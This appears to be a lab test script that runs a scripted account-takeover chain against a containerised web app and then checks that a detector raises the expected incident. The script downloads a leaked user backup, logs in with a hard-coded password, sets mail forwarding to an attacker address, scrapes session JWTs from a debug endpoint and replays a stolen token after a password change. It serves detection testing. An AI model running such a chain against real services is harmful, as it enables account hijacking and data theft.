#!/bin/bash
# S3 - attack: full B1-B5 chain in the documented order.
set -u
source "$(dirname "$0")/common.sh"

out=$(begin_result S3)
reset_lab

docker exec -i "$ATTACKER" bash -s <<'EOS'
set -e
BASE=http://172.26.0.2:8000

# B1 credential compromise
curl -s "$BASE/backup/users.csv" >/tmp/s3_leak.csv

# B2 account hijack
curl -s -o /dev/null -c /tmp/s3_c.jar -X POST "$BASE/login" \
    --data-urlencode 'username=user01@datn.local' \
    --data-urlencode 'password=Us3r01_DATN!2026'
curl -s -o /dev/null -b /tmp/s3_c.jar -c /tmp/s3_c.jar \
    -X POST "$BASE/profile" --data-urlencode 'phone=+84-900-000-000'

# B3 mailbox hijack
curl -s -o /dev/null -b /tmp/s3_c.jar -c /tmp/s3_c.jar \
    -X POST "$BASE/mail/forward" --data-urlencode 'target=attacker@datn.local'
curl -s -o /dev/null -b /tmp/s3_c.jar -c /tmp/s3_c.jar \
    -X POST "$BASE/mail/send" \
    --data-urlencode 'to=user01@datn.local' \
    --data-urlencode 'subject=Forward test' \
    --data-urlencode 'body=forwarded body'

# B4 token hijack
curl -s "$BASE/debug/sessions" -o /tmp/s3_sessions.json
JWT=$(jq -r '.sessions[] | select(.type=="jwt" and .user_id=="user01@datn.local") | .token' \
    /tmp/s3_sessions.json | head -1)
echo "$JWT" >/tmp/s3_victim.jwt
curl -s -o /dev/null -H "Authorization: Bearer $JWT" "$BASE/api/me"
curl -s -o /dev/null -H "Authorization: Bearer $JWT" "$BASE/api/mailbox/summary"
EOS

# B5 baseline password change on the victim
docker exec -i "$VICTIM" bash -s <<'EOS'
set -e
cd /home/ubuntu
./change_password_baseline.sh >/tmp/s3_pw.out 2>&1 || true
EOS

# Replay the old token after the password change
docker exec -i "$ATTACKER" bash -s <<'EOS'
set -e
JWT=$(cat /tmp/s3_victim.jwt)
curl -s -o /dev/null -H "Authorization: Bearer $JWT" \
    http://172.26.0.2:8000/api/me
EOS

run_detect "$out"
save_meta "$out" S3 attack "1 incident CRITICAL (risk 100), 5 alert" \
    '{"incidents":1,"alerts":5,"severity":"critical","risk_score":100}'
